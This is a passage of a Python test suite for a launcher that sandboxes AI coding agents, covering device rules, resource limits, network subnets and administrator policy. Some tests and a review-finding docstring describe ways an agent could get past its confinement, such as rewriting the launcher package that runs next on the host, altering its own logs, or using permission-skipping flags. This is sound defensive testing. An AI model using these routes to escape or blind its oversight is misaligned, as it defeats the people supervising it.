    assert plan["devices"] == [{"path": str(dev / "dri"), "kind": "dir"}, {"path": str(dev / "kfd"), "kind": "node"}]
    run = m.run("--gpu", "rocm")
    assert (f"type=bind,src={dev / 'dri'},dst={dev / 'dri'},rw,dev" if m.backend == "podman"
            else f"--dev-bind {dev / 'dri'} {dev / 'dri'}") in run.joined


@devices
def gpu_nvidia(m, dev):
    if m.backend == "podman":
        m.refused("--gpu", "nvidia", match="no CDI specification")
        (m.tmp / "cdi").mkdir()
        (m.tmp / "cdi/nvidia.yaml").write_text("kind: nvidia.com/gpu\n")
        assert m.plan("--gpu", "nvidia")["devices"] == [{"path": "nvidia.com/gpu=all", "kind": "cdi"}]
        assert "--device nvidia.com/gpu=all" in m.run("--gpu", "nvidia").joined
    else:
        assert [d["path"] for d in m.plan("--gpu", "nvidia")["devices"]] == [
            str(dev / n) for n in ("nvidia-uvm", "nvidia0", "nvidiactl")]
        (dev / "nvidia0").unlink()
        m.refused("--gpu", "nvidia", match="is the NVIDIA driver loaded")


@devices
def remote_podman_gets_no_host_devices(m, dev):
    if m.backend == "bwrap":
        m.refused("--podman-url", "unix:///x/podman.sock", match="apply only to Podman")
        return
    m.refused("--podman-url", "unix:///x/podman.sock", "--device", str(dev / "kvm"), match="name devices of this host")
    m.refused("--podman-url", "unix:///x/podman.sock", "--gpu", "dri", match="name devices of this host")
    assert m.plan("--podman-url", "unix:///x/podman.sock", "--gpu", "nvidia")["devices"][0]["kind"] == "cdi"


def plug_pico(m, dev):
    """A Raspberry Pi Pico on USB in a fake sysfs, its nodes in the fake /dev (see tests/test_devices.py)."""
    from test_devices import FakeUsb
    usb = FakeUsb(m.tmp, m.monkeypatch, devices=s.load_devices_module(), launcher=None, dev=dev)
    usb.plug()
    return usb


def device_rules(m, *rules, defaults=None):
    return str(m.private_file("device-rules.json", json.dumps(
        {"version": 1, **({"defaults": {"devices": defaults}} if defaults else {}), "devices": list(rules)})))


@devices
def device_by_usb_identity(m, dev):
    plug_pico(m, dev)
    nodes = [str(dev / "bus/usb/001/005"), str(dev / "ttyACM0")]
    plan = m.plan("--device", "usb:2e8a:000a:E6609CB2")
    assert plan["devices"] == [{"path": node, "kind": "node"} for node in nodes]
    assert plan["device_grants"][0]["by"] == "identity" and plan["device_grants"][0]["track"] is True
    run = m.run("--device", "usb:2e8a:000a")
    for node in nodes:
        assert (f"--device {node}" if m.backend == "podman" else f"--dev-bind {node} {node}") in run.joined
    assert run.device_grants[0]["device"]["serial"] == "E6609CB2" and run.device_grants[0]["state"] == "attached"
    assert "watch_devices" in m.threads and run.run_record["log_debug"] is False
    m.refused("--device", "usb:2e8a:000a:OTHER", match="no such USB device")
    m.refused("--device", "usb:2e8a", match="usb:VENDOR:PRODUCT")
    # A rule set allowing only this device by its IDs and serial.
    only = device_rules(m, {"id": "pico", "decision": "allow", "usb": "2e8a:000a", "serial": "E6609CB2"},
                        defaults="deny")
    grants = m.plan("--rules", only, "--device", "usb:2e8a:000a")["device_grants"]
    assert grants[0]["rule"] == "pico" and grants[0]["decision"] == "allow"
    m.refused("--rules", only, "--device", str(dev / "kvm"), match="USB IDs of the device .* cannot be read")


@devices
def device_rules_deny_ask_and_allow(m, dev):
    rules = device_rules(m, {"id": "no-cams", "decision": "deny", "node": "/dev/video*", "reason": "no cameras"},
                         {"id": "ask-kvm", "decision": "ask", "node": "/dev/kvm"})
    m.refused("--rules", rules, "--device", str(dev / "video0"), match="no cameras")
    plan = m.plan("--rules", rules, "--device", str(dev / "kvm"), "--device", str(dev / "ttyACM0"))
    assert plan["devices"] == [{"path": str(dev / "ttyACM0"), "kind": "node"}]  # kvm waits for the question
    assert [(g["value"], g["state"], g["rule"]) for g in plan["device_grants"]] == [
        (str(dev / "kvm"), "held", "ask-kvm"), (str(dev / "ttyACM0"), "attached", None)]
    assert plan["rulesets"][0]["devices"] == ["no-cams", "ask-kvm"]
    run = m.run("--rules", rules, "--device", str(dev / "kvm"), "--device", str(dev / "ttyACM0"))
    assert str(dev / "kvm") not in run.joined and str(dev / "ttyACM0") in run.joined
    assert "held for a question" in run.err and {"watch_devices", "watch"} <= set(m.threads)
    held = [g for g in run.device_grants if g["state"] == "held"]
    assert held[0]["pending"] == [str(dev / "kvm")] and held[0]["source"] == "start"
    assert run.device_rules[0]["devices"][0]["id"] == "no-cams"
    m.refused("--rules", rules, "--ask", "off", "--device", str(dev / "kvm"), match="--ask is off")


@devices
def device_rules_of_the_policy_win(m, dev):
    m.policy(rules={"version": 1, "devices": [{"id": "admin-no-tty", "decision": "deny", "node": "/dev/ttyACM*"}]})
    mine = device_rules(m, {"id": "my-tty", "decision": "allow", "node": "/dev/ttyACM*"})
    m.refused("--rules", mine, "--device", str(dev / "ttyACM0"), match="admin-no-tty")
    assert m.plan("--rules", mine, "--device", str(dev / "kvm"))["devices"] == [{"path": str(dev / "kvm"), "kind": "node"}]


@devices
def device_allow_list_refuses_the_gpu_too(m, dev):
    only = device_rules(m, {"id": "pico", "decision": "allow", "usb": "2e8a:000a"}, defaults="deny")
    m.refused("--rules", only, "--gpu", "dri", match="its default is deny")
    m.refused("--rules", only, "--device", str(dev / "kvm"), match="cannot be read")  # not in the fake sysfs


# --- resource limits ----------------------------------------------------------------------------------------

LIMITS, limits = scenarios()


@limits
def default_limits(m):
    assert m.plan()["limits"] == {"memory": "8g", "cpus": "4", "pids": 4096}
    run = m.run()
    if m.backend == "podman":
        assert ["--memory", "8g", "--cpus", "4", "--pids-limit", "4096"] == run.command[
            run.command.index("--memory"):run.command.index("--memory") + 6]
    else:
        prefix = s.limits_prefix(run.a)
        assert "MemoryMax=8G" in prefix and "CPUQuota=400%" in prefix and "TasksMax=4096" in prefix


@limits
def chosen_and_switched_off_limits(m):
    assert m.plan("--memory", "512m", "--cpus", "1.5", "--pids", "64")["limits"] == {
        "memory": "512m", "cpus": "1.5", "pids": 64}
    assert m.plan("--memory", "none", "--cpus", "none", "--pids", "none")["limits"] == {}
    run = m.run("--memory", "none", "--cpus", "none", "--pids", "none")
    assert "--memory" not in run.command and "--pids-limit" not in run.command


@limits
def limits_without_systemd_or_controllers(m):
    m.monkeypatch.setattr(s, "delegated_controllers", lambda path=None: {"pids"})
    plan = m.plan()
    assert plan["limits"] == {"pids": 4096}
    m.monkeypatch.setattr(s, "user_manager_running", lambda: False)
    assert m.plan()["limits"] == {}
    assert "--memory, --cpus and --pids are not enforced" in m.run().err


@limits
def invalid_limits(m):
    m.refused("--memory", "lots", match="--memory expects a size")
    m.refused("--cpus", "99", match="--cpus expects a number from 0.01 to 8")
    m.refused("--pids", "8", match="--pids expects a number of at least 16")


# --- display: GUI, VNC, Wayland, tmux -------------------------------------------------------------------------

DISPLAY, display = scenarios()


@display
def gui(m):
    plan = m.plan("--gui", "--gui-screen", "800x600x16")
    assert plan["gui"] == {"display": s.GUI_DISPLAY, "screen": "800x600x16", "vnc": False}
    run = m.run("--gui")
    assert json.loads(run.files["gui.json"])["screen"] == "1920x1080x24" and run.env["DISPLAY"] == s.GUI_DISPLAY
    if m.backend == "podman":
        assert "--shm-size=1g" in run.create
    assert "gui.json" not in m.run().files and "DISPLAY" not in m.run().env


@display
def audio_virtual(m):
    """--audio virtual: in the plan, a sink inside the sandbox (audio.json, PULSE_SERVER); none without it."""
    assert m.plan("--audio", "virtual")["audio"] == "virtual" and m.plan()["audio"] is None
    run = m.run("--audio", "virtual")
    assert json.loads(run.files["audio.json"]) == {"kind": "virtual"}
    assert run.env["PULSE_SERVER"] == f"unix:{s.RUNTIME.AUDIO_SOCKET}"
    plain = m.run()
    assert "audio.json" not in plain.files and "PULSE_SERVER" not in plain.env


@display
def gui_vnc(m):
    vnc = m.tmp / "vnc"
    plan = m.plan("--gui-vnc", str(vnc))
    assert plan["gui"]["vnc"] is True  # implies --gui
    run = m.run("--gui-vnc", str(vnc))
    assert m.mount(vnc, s.VNC_DIR) in run.joined and stat.S_IMODE(vnc.stat().st_mode) == 0o700
    m.warned("--gui-vnc", str(m.work / "vnc"), match="--gui-vnc .*VNC socket")  # you decide: given, said


@display
def gui_wayland(m):
    m.refused("--gui-wayland", match="--gui-wayland requires WAYLAND_DISPLAY")
    m.monkeypatch.setenv("WAYLAND_DISPLAY", "wayland-9")
    m.refused("--gui-wayland", match="Wayland socket not found")
    import socket
    sock = socket.socket(socket.AF_UNIX)
    path = Path(os.environ["XDG_RUNTIME_DIR"]) / "wayland-9"
    sock.bind(str(path))
    try:
        run = m.run("--gui-wayland")
        assert run.env["WAYLAND_DISPLAY"] == "wayland-0" and run.env["XDG_RUNTIME_DIR"] == "/run/user/0"
        assert m.mount(path, s.WAYLAND_TARGET) in run.joined and "--gui-wayland gives the agent access" in run.err
    finally:
        sock.close()


@display
def bad_screen(m):
    for value in ("800x600", "8x600x24", "800x600x12"):
        m.refused("--gui-screen", value, match="--gui-screen expects")


@display
def tmux_choice(m):
    assert m.plan()["tmux"] is False  # --no-tmux from the matrix's command line
    assert m.run().config["tmux"] is False
    a = s.parse_args([m.agent, "--backend", m.backend, "--tmux"])
    assert s.resolve_tmux(a) is True


# --- logs ---------------------------------------------------------------------------------------------------

LOGS, logs = scenarios()


@logs
def log_dir(m):
    logs_dir = m.tmp / "logs"
    plan = m.plan("--log-dir", str(logs_dir))
    assert plan["log_dir"] == str(logs_dir) and plan["proxy"]["log_dir"] == str(logs_dir)
    run = m.run("--log-dir", str(logs_dir))
    assert "add @denied4" in run.firewall and run.files["resolv.conf"] == "nameserver 127.0.0.1\n"
    assert run.config["watch"][:2] == ["/work", "/root"]  # file access is logged with an explicit --log-dir
    assert m.mount(logs_dir, s.LOG_DIR) in run.joined


@logs
def default_log_dir_only_for_the_proxy(m):
    run = m.run()
    assert run.config["watch"] == [] and "add @denied4" in run.firewall  # the default directory logs denials
    run = m.run("--no-proxy")
    assert run.a.log_dir is None and "@denied4" not in run.firewall
    assert run.files["resolv.conf"].startswith("# DNS is pinned")


@logs
def log_dir_refusals(m):  # you decide: given, and what the agent can do with the log is said
    m.warned("--log-dir", str(m.work / "logs"), match="--log-dir .*connection log")
    m.warned("--state-dir", str(m.tmp / "state"), "--log-dir", str(m.tmp / "state/logs"),
             match="--log-dir .* a workspace, mount or --state-dir: the agent can read and rewrite")


# --- MCP servers ----------------------------------------------------------------------------------------------

MCP, mcp = scenarios()


@mcp
def mcp_demo(m):
    plan = m.plan("--mcp", "demo")
    assert [{key: entry[key] for key in ("name", "instance", "socket", "own_limits")} for entry in plan["mcp"]] == \
        [{"name": "demo", "instance": "demo", "socket": str(s.mcp_socket_dir("demo") / "server.sock"),
          "own_limits": False}]
    assert plan["mcp"][0]["limits"]["memory"] == "8g" and plan["mcp"][0]["limits"]["pids"] == 4096
    run = m.run("--mcp", "demo", "--mcp", "demo")
    assert m.mcp_started == ["demo"]
    assert (f"src={s.mcp_socket_dir('demo')},dst={s.MCP_UPSTREAM_DIR}/demo" if m.backend == "podman"
            else f"--ro-bind {s.mcp_socket_dir('demo')} {s.MCP_UPSTREAM_DIR}/demo") in run.joined
    command = run.config["command"]
    if m.agent == "claude":
        assert json.loads(command[command.index("--mcp-config") + 1])["mcpServers"]["demo"]["command"] == "python3"
    elif m.agent == "codex":
        assert 'mcp_servers.demo.command="python3"' in command
    else:
        assert json.loads(run.env["OPENCODE_CONFIG_CONTENT"])["mcp"]["demo"]["type"] == "local"


@mcp
def mcp_refusals(m):
    m.refused("--mcp", "bad name", match="--mcp NAME")
    # Offline the server is still reached over its socket.
    assert m.plan("--offline", "--mcp", "demo")["mcp"][0]["name"] == "demo"


# --- administrator policy ---------------------------------------------------------------------------------------

POLICY, policy = scenarios()


@policy
def forbid_on_the_command_line(m):
    m.policy(forbid=["--no-proxy", "--privacy-check=off", "--ask=off"], message="see handbook")
    m.refused("--no-proxy", match=r"--no-proxy is not allowed by the administrator's policy .*\(see handbook\)")
    m.refused("--privacy-check", "off", match="--privacy-check=off is not allowed")
    m.refused("--ask", "off", match="--ask=off is not allowed")
    assert m.run("--privacy-check", "always").proxy["push_check"]  # another value is fine


@policy
def forbid_through_short_forms_and_profiles(m):
    m.policy(forbid=["--egress-all-allow", "--dangerously-skip-permissions"])
    m.refused("-E", match="--egress-all-allow is not allowed")
    m.refused("--profile", "egress-all", match="--egress-all-allow is not allowed")
    m.refused("-D", match="--dangerously-skip-permissions is not allowed")


@policy
def forbid_one_preset_leaves_the_others(m):
    """Regression: the presets share one list; forbidding --allow-github refused --allow-pypi too."""
    m.policy(forbid=["--allow-github"])
    assert m.plan("--allow-pypi")["https_hosts"][-2:] == s.PRESETS["pypi"]
    m.refused("--allow-github", match="--allow-github is not allowed")
    m.refused("--profile", "development", match="--allow-github is not allowed")
    m.monkeypatch.setenv("GH_PAT", TOKEN)
    m.refused("--git-token-env", "https://github.com=GH_PAT", match="--allow-github is not allowed")


@policy
def forbid_no_tmux(m):
    """Regression: --no-tmux stores False against the default None and slipped through."""
    m.policy(forbid=["--no-tmux"])
    m.refused(match="--no-tmux is not allowed")  # the matrix's command line has --no-tmux


@policy
def forbid_dns_covers_what_implies_it(m):
    """Regression: --nameserver (and --egress-all-allow) give DNS like --dns, but passed a forbidden --dns."""
    m.policy(forbid=["--dns"])
    for options in (["--dns"], ["--profile", "dns"], ["--nameserver", "9.9.9.9"], ["--egress-all-allow"]):
        m.refused(*options, match="--dns is not allowed")
    assert m.plan()["nameservers"] == []


@policy
def forbid_against_the_project_file(m):
    m.policy(forbid=["--no-proxy", "--allow-host"])
    m.project_file({"options": ["--no-proxy"]})
    m.refused(match="--no-proxy is not allowed")
    m.project_file({"options": ["--allow-host", "example.org"]})
    m.refused(match="--allow-host is not allowed")
    m.project_file({"options": ["--allow-pypi"]})
    assert "pypi.org" in m.plan()["https_hosts"]


@policy
def backends(m):
    m.policy(backends=["podman"])
    if m.backend == "bwrap":
        m.refused(match="The backend bwrap is not allowed")
    else:
        assert m.plan()["backend"] == "podman"


@policy
def network_ceiling(m):
    m.policy(allow_within=["10.0.0.0/8"], allow_hosts=["pypi.org", "files.pythonhosted.org", "*.corp.example"])
    plan = m.plan("--allow", "10.2.0.0/16", "--allow-tcp", "10.0.0.5:5432", "--allow-pypi",
                  "--allow-host", "git.corp.example")
    assert provider(m)[0] in plan["https_hosts"] and "git.corp.example" in plan["https_hosts"]
    m.refused("--allow", "192.0.2.0/24", match="192.0.2.0/24 lies outside the networks")
    m.refused("--allow-tcp", "192.0.2.5:22", match="192.0.2.5 lies outside")
    m.refused("--dns", match="1.1.1.1 lies outside")
    m.refused("--egress-all-allow", match="--egress-all-allow reaches beyond")
    m.refused("--allow-github", match="github.com is not among the hosts")
    m.refused("--frontier", match="is not among the hosts")
    if m.backend == "podman":
        m.refused("--allow-host-port", "3000", match="127.0.0.1 lies outside")
    run = m.run("--allow", "10.2.0.0/16")
    assert run.config["policy"]["allow_within"] == ["10.0.0.0/8"]


# --- project file (.sandbox-ai.json) ------------------------------------------------------------------------------

PROJECT, project = scenarios()


@project
def options_merge_and_the_command_line_adds(m):
    m.project_file({"options": ["--allow-pypi", "--memory", "2g"], "agent_args": ["--from-file"]})
    plan = m.plan("--allow-host", "example.org")
    assert plan["project_config"] == str(m.work / s.CONFIG_NAME)
    assert plan["https_hosts"] == provider(m) + s.PRESETS["pypi"] + ["example.org"]
    assert plan["limits"]["memory"] == "2g" and plan["agent_args"] == ["--from-file"]
    # The command line wins for single values and replaces the agent arguments.
    assert m.plan("--memory", "4g")["limits"]["memory"] == "4g"
    run = m.run(agent_args=["--mine"])
    assert run.config["command"][-1] == "--mine" and "--from-file" not in run.config["command"]
    assert m.plan("--no-config")["project_config"] is None


@project
def file_offline_against_command_line_allow(m):
    m.project_file({"options": ["--offline"]})
    assert m.plan()["offline"] is True
    m.refused("--allow-host", "example.org", match="--offline conflicts")
    m.project_file({"options": ["--no-proxy"]})
    m.refused("--token-proxy", match="--token-proxy needs the connection proxy")


@project
def auth_choice_of_the_command_line_replaces_the_files(m):
    login = m.private_file("login.json", '{"fixture": "file"}')
    m.project_file({"options": ["--auth-file", str(login)]})
    assert m.plan()["auth_mode"] == "file" and m.plan()["auth_file"] == str(login)
    assert m.plan("--no-auth")["auth_mode"] == "none"
    other = m.private_file("other.json", '{"fixture": "other"}')
    assert m.plan("--auth-file", str(other))["auth_file"] == str(other)
    target = s.AUTH_TARGETS[m.agent]
    copied = m.plan("--copy", f"{other}:{target}")
    assert copied["auth_mode"] == "manual" and copied["auth_file"] is None
    m.project_file({"options": ["--no-auth"]})
    assert m.plan("--copy-auth")["auth_mode"] == "copy"
    # Two choices on the command line are still one too many.
    m.refused("--copy-auth", "--auth-file", str(other), match="Choose one of")
    run = m.run("--auth-file", str(other))
    assert run.auth == ('{"fixture": "other"}', 0o600)
    assert m.run().auth is None  # the file's --no-auth


@project
def import_codex_auth_is_opencode_only(m):
    codex = m.private_file("codex-auth.json", json.dumps({"tokens": {}}))
    if m.agent != "opencode":
        m.refused("--import-codex-auth", str(codex), match="--import-codex-auth is supported only for OpenCode")
        m.project_file({"options": ["--import-codex-auth", str(codex)]})
        m.refused(match="--import-codex-auth is supported only for OpenCode")
    else:
        m.project_file({"options": ["--no-auth"]})
        assert m.plan("--import-codex-auth", str(codex))["auth_mode"] == "codex_import"


@project
def refused_files(m):
    path = m.project_file({"options": ["--allow-pypi"]}, trust=False)
    m.refused(match="is not trusted")
    s.trust_config(path)
    path.write_text(path.read_text().replace("pypi", "github"))
    m.refused(match="changed since it was trusted")
    for options, message in ((["--session", "x"], "option --session is not allowed"),
                             (["--workspace", "/elsewhere"], "option --workspace is not allowed"),
                             (["--state-dir", "relative"], "use absolute paths"),
                             (["--dry-run"], "option --dry-run is not allowed")):
        m.project_file({"options": options})
        m.refused(match=message)
    other = next(agent for agent in AGENTS if agent != m.agent)
    m.project_file({"agent": other})
    m.refused(match=f"is for {other}")
    path.unlink()
    m.refused(match="trusted project configuration .* is missing")


@project
def file_workspaces_and_kits(m):
    extra = m.tmp / "lib"
    extra.mkdir()
    m.project_file({"workspaces": [str(extra)], "options": ["--no-memory", "--no-default-kit"]})
    plan = m.plan()
    assert plan["workspaces"] == [{"host": str(m.work), "sandbox": "/work"},
                                  {"host": str(extra), "sandbox": "/workspaces/lib"}]
    assert plan["kits"]["memory"] is None and plan["kits"]["sources"] == []
    run = m.run()
    assert m.mount(extra, "/workspaces/lib") in run.joined


# --- workspaces, files and the agent's own options ------------------------------------------------------------

AGENT, agent_options = scenarios()


@agent_options
def workspaces_and_mounts(m):
    data = m.tmp / "data"
    data.mkdir()
    run = m.run("--workspace-ro", "--mount", f"{data}:/opt/data:ro")
    assert run.config["watch"] == [] and m.plan("--workspace-ro")["workspace_mode"] == "ro"
    if m.backend == "podman":
        assert f"src={m.work},dst=/work,ro" in run.joined and f"src={data},dst=/opt/data,ro" in run.joined
    else:
        assert f"--ro-bind {m.work} /work" in run.joined and f"--ro-bind {data} /opt/data" in run.joined
    m.refused("--mount", f"{data}:/work:rw", match="Use --workspace to mount /work")
    m.refused("--mount", f"{data}:/etc/x:ro", match="Mount destinations must be under /work, /mnt or /opt")
    m.refused("--workspace", f"{m.work},{m.work / 'sub'}", match="Workspaces must not overlap")


@agent_options
def package_outside_agent_trees(m):
    """Review finding (HIGH): started from sandbox-ai.pyz or the AppImage, the package file and its unpacked copy in a
    workspace, an rw mount or --state-dir let the agent rewrite what runs next on the host: you decide - given, said."""
    package = m.work / "sandbox-ai.pyz"
    package.write_bytes(b"#!/bin/sh\n")
    copy = s.HERE.parent  # the launcher's own tree stands for the copy (it must hold the launcher)
    m.monkeypatch.setenv("SANDBOX_AI_PACKAGE", str(package))
    m.monkeypatch.setenv("SANDBOX_AI_PACKAGE_COPY", str(copy))
    m.warned(match="contains .*sandbox-ai.pyz")
    elsewhere = m.tmp / "bin"
    package.rename(elsewhere / "sandbox-ai.pyz")
    m.monkeypatch.setenv("SANDBOX_AI_PACKAGE", str(elsewhere / "sandbox-ai.pyz"))
    assert m.plan()["workspace"] == str(m.work)
    m.warned("--mount", f"{elsewhere}:/opt/tools:rw", match="--mount .* contains .*sandbox-ai.pyz")
    m.warned("--state-dir", str(copy / "state"), match="--state-dir .* lies in .*the copy sandbox-ai runs in")
    cache = m.tmp / "host" / ".cache" / "sandbox-ai"  # where the copies live (review finding): said
    (cache / "pyz").mkdir(parents=True)
    m.warned("--mount", f"{cache}:/mnt/c:rw", match=r"\.cache/sandbox-ai")
    m.warned("--mount", f"{cache / 'pyz'}:/mnt/c:rw", match=r"lies in .*\.cache/sandbox-ai")


@agent_options
def environment_variables(m):
    m.monkeypatch.setenv("MATRIX_VALUE", "visible")
    run = m.run("--env", "MATRIX_VALUE")
    assert run.env["MATRIX_VALUE"] == "visible" and run.config["secret_names"] == ["MATRIX_VALUE"]
    assert "visible" not in json.dumps(m.plan("--env", "MATRIX_VALUE"))
    m.refused("--env", "PATH", match="Sandbox-owned variable cannot be overridden: PATH")
    m.refused("--env", "MATRIX_UNSET", match="Host variable is not set")


def own_command(command):
    """The agent's own command of a sandbox's COMMAND: without what sandbox-ai runs before it at a start (/bin/sh -c
    LINES AGENT ARGS: with_start_prelude - Codex's device sign-in where the sandbox has no login)."""
    return command[3:] if command[:2] == ["/bin/sh", "-c"] and command[2].rstrip().endswith('exec "$0" "$@"') \
        else command


@agent_options
def dangerously_skip_permissions(m):
    run = m.run("-D")
    assert own_command(run.config["command"])[1:1 + len(s.DANGER_ARGS[m.agent])] == s.DANGER_ARGS[m.agent]
    assert all(run.env[k] == v for k, v in s.DANGER_ENV[m.agent].items())
    if m.agent == "codex":
        # The bypass replaces Codex's own sandbox switch.
        assert "--dangerously-bypass-approvals-and-sandbox" in run.config["command"]
        assert "danger-full-access" not in run.config["command"]
    plain = m.run()
    assert not any(flag in plain.config["command"] for flag in s.DANGER_ARGS[m.agent])
    assert (own_command(plain.config["command"])[1:3] == ["--sandbox", "danger-full-access"]) == (m.agent == "codex")
    # An interactive Codex start with nothing else configured for its login: its device sign-in first, where the
    # sandbox then has none; every other agent's command is the agent's own.
    assert (plain.config["command"][:2] == ["/bin/sh", "-c"] and "login --device-auth" in plain.config["command"][2]) \
        == (m.agent == "codex")
    assert own_command(m.run("--no-auth").config["command"]) == m.run("--no-auth").config["command"]


@agent_options
def local_config_is_opencode_only(m):
    config = m.private_file("opencode.json", json.dumps({"provider": {}}))
    if m.agent != "opencode":
        m.refused("--local-config", str(config), match="--local-config requires OpenCode")
        return
    plan = m.plan("--local-config", str(config), "--allow-tcp", "192.0.2.20:11434")
    assert plan["https_hosts"] == [] and plan["allow_tcp"] == ["192.0.2.20:11434"]  # no cloud provider
    run = m.run("--local-config", str(config), "--allow-tcp", "192.0.2.20:11434")
    assert run.env["OPENCODE_CONFIG"] == "/root/.config/opencode/opencode.jsonc"
    assert ".config/opencode/opencode.jsonc" in run.home_files


@agent_options
def image_binary_and_runtime(m):
    run = m.run("--image", "localhost/custom:1")
    other = next(agent for agent in AGENTS if agent != m.agent)
    if m.backend == "podman":
        assert "localhost/custom:1" in run.command and own_command(run.config["command"])[0] == m.agent
        assert m.run("--binary", "/opt/agent/bin/x").config["command"][0] == "/opt/agent/bin/x"
        m.refused("--runtime", "/opt", match="--runtime applies only to bwrap")
    else:
        # bwrap runs the host's executable, found on PATH and resolved.
        assert own_command(run.config["command"])[0] == str(m.tmp / "bin" / m.agent)
        assert m.run("--binary", other).config["command"][0] == str(m.tmp / "bin" / other)


# --- the sandbox's own network: --subnet, --subnet6, defaults.json, the policy's subnet_within -----------------

SUBNET, subnet = scenarios()


def defaults_json(document):
    path = Path(os.environ["HOME"]) / ".config/sandbox-ai/defaults.json"
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(json.dumps({"version": 1, **document}))
    return path


def network_value(run):
    return run.create[run.create.index("--network") + 1]


@subnet
def subnet_moves_only_the_sandbox(m):
    plan = m.plan("--subnet", "10.20.0.0/24")
    assert plan["sandbox_network"]["ipv4"] == {"subnet": "10.20.0.0/24", "address": "10.20.0.100",
                                               "gateway": "10.20.0.2", "dns": "10.20.0.3", "from": "--subnet"}
    run, plain = m.run("--subnet", "10.20.0.0/24"), m.run()
    if m.backend == "podman":
        assert network_value(run) == s.POD_NETWORK + ",-a,10.20.0.100,-n,24,-g,10.20.0.2,--dns-forward,10.20.0.3"
    else:
        assert "--cidr=10.20.0.0/24" in run.slirp and not any("--cidr" in part for part in plain.slirp)
    assert "sandbox network --subnet 10.20.0.0/24: the sandbox 10.20.0.100, gateway 10.20.0.2" in run.err
    # Nothing else follows the sandbox's address: the firewall, the proxy's redirect (to loopback), the resolver
    # files and what the proxy allows are those of a start without --subnet.
    assert run.firewall == plain.firewall and "redirect to :" in run.firewall
    own = re.compile(r" agent-[a-z]+-[0-9a-f]+")  # (the run's own host name differs from run to run)
    for name in ("resolv.conf", "nsswitch.conf", "hosts"):
        assert own.sub("", run.files[name]) == own.sub("", plain.files[name]), name
    assert run.proxy["allow"] == plain.proxy["allow"]
    assert "10.20.0" not in run.firewall + json.dumps(run.proxy) + json.dumps(run.config)
    assert run.run_record["subnets"] == ["10.20.0.0/24"] and plain.run_record["subnets"] == []


@subnet
def default_layout_per_backend(m):
    network = m.plan()["sandbox_network"]
    if m.backend == "podman":
        assert network == {"ipv4": {"subnet": None, "from": "the host's addresses (pasta)"},
                           "ipv6": {"subnet": None, "from": "the host's addresses (pasta)"}}
    else:
        assert network["ipv4"]["subnet"] == "10.0.2.0/24" and network["ipv6"]["subnet"] == "fd00::/64"
    assert m.plan("--offline")["sandbox_network"] is None


@subnet
def subnet6_is_podman_only(m):
    if m.backend == "bwrap":
        m.refused("--subnet6", "fd20::/64", match=r"slirp4netns \(bwrap\) has no IPv6 option")
        return
    run = m.run("--subnet6", "fd20::/64")
    assert network_value(run) == s.POD_NETWORK + ",-a,fd20::100,-g,fd20::2"  # pasta: IPv6 is always a /64
    both = network_value(m.run("--subnet", "10.20.0.0/24", "--subnet6", "fd20::/64", "--allow-host-port", "3000"))
    assert "-T,3000" in both and "-a,10.20.0.100,-n,24,-g,10.20.0.2,-a,fd20::100,-g,fd20::2" in both


@subnet
def subnet_refusals(m):
    m.refused("--offline", "--subnet", "10.20.0.0/24", match="--offline conflicts")
    m.refused("--subnet", "192.168.0.0/16", match="overlaps 192.168.1.0/24, a network this host routes to")
    m.refused("--subnet", "10.20.0.0/26", match="/8 to /25")
    m.refused("--subnet", "8.8.8.0/24", match="not a private range")
    m.refused("--subnet", "127.0.0.0/8", match="loopback")
    m.refused("--subnet", "10.20.0.100/24", match="give the network address, 10.20.0.0/24")
    m.refused("--subnet", "fd20::/64", match="an IPv4 network")
    if m.backend == "podman":
        m.refused("--network", "lab", "--subnet", "10.20.0.0/24", match="with --network the Podman network decides")
        m.refused("--subnet6", "fd17:625c:f037:2::/64", match="a network this host routes to")


@subnet
def subnet_cannot_hide_allowed_destinations(m):
    """An allowed address inside the sandbox's own network would reach its gateway or DNS forwarder instead
    (slirp4netns's gateway leads to the host): refused, however the address came in."""
    for options, message in ((["--allow", "10.0.0.0/8"], "--allow 10.0.0.0/8 lies inside"),
                             (["--allow-tcp", "10.20.0.2:22"], "--allow-tcp 10.20.0.2:22 lies inside"),
                             (["--nameserver", "10.20.0.2"], "the nameserver 10.20.0.2 lies inside")):
        m.refused("--subnet", "10.20.0.0/24", *options, match=message)
    # A name that resolves into it at the start (a pinned host's address).
    m.monkeypatch.setattr(s, "resolve_hosts", lambda hosts: {h: ["10.20.0.7"] for h in hosts})
    m.monkeypatch.setattr(s, "resolve_pod_hosts", lambda a, hosts: {h: ["10.20.0.7"] for h in hosts})
    m.refused("--subnet", "10.20.0.0/24", match=r"10.20.0.7 \(an allowed host's address\) lies inside")


@subnet
def nameserver_at_the_dns_forwarder(m):
    """.3 is the backend's DNS forwarder to the host's resolvers (slirp4netns's own, pasta's --dns-forward)."""
    run = m.run("--subnet", "10.20.0.0/24", "--nameserver", "10.20.0.3")
    assert run.files["resolv.conf"] == "nameserver 10.20.0.3\n"
    assert "ip daddr 10.20.0.3 udp dport 53 accept" in run.firewall
    if m.backend == "podman":
        assert network_value(run).endswith(",--dns-forward,10.20.0.3")


@subnet
def user_defaults_file(m):
    path = defaults_json({"subnet": "10.30.0.0/24", "subnet6": "fd30::/64"})
    network = m.plan()["sandbox_network"]
    assert network["ipv4"]["subnet"] == "10.30.0.0/24" and network["ipv4"]["from"] == str(path)
    # slirp4netns cannot move IPv6: the default is left out on bwrap, without an error.
    assert network["ipv6"]["subnet"] == ("fd30::/64" if m.backend == "podman" else "fd00::/64")
    assert m.plan("--subnet", "10.31.0.0/24")["sandbox_network"]["ipv4"]["subnet"] == "10.31.0.0/24"
    assert m.plan("--offline")["sandbox_network"] is None  # no network to give it to
    if m.backend == "podman":
        assert m.plan("--network", "lab")["sandbox_network"] is None
    # A default that clashes with this run's destinations is refused, naming where it came from.
    m.refused("--allow-tcp", "10.30.0.9:22", match=f"--subnet 10.30.0.0/24 \\(from {path}\\)")
    path.write_text(json.dumps({"version": 1, "subnet": "8.8.8.0/24"}))
    m.refused(match="not a private range")


@subnet
def project_file_sets_the_subnet(m):
    m.project_file({"options": ["--subnet", "10.40.0.0/24"]})
    assert m.plan()["sandbox_network"]["ipv4"]["subnet"] == "10.40.0.0/24"
    assert m.plan("--subnet", "10.41.0.0/24")["sandbox_network"]["ipv4"]["subnet"] == "10.41.0.0/24"
    # The file cannot use its own subnet to swallow an address it allows.
    m.project_file({"options": ["--subnet", "10.40.0.0/24", "--allow", "10.40.0.0/16"]})
    m.refused(match="--allow 10.40.0.0/16 lies inside")


@subnet
def policy_default_and_ceiling(m):
    m.policy(subnet="10.200.0.0/24", subnet_within=["10.200.0.0/16"])
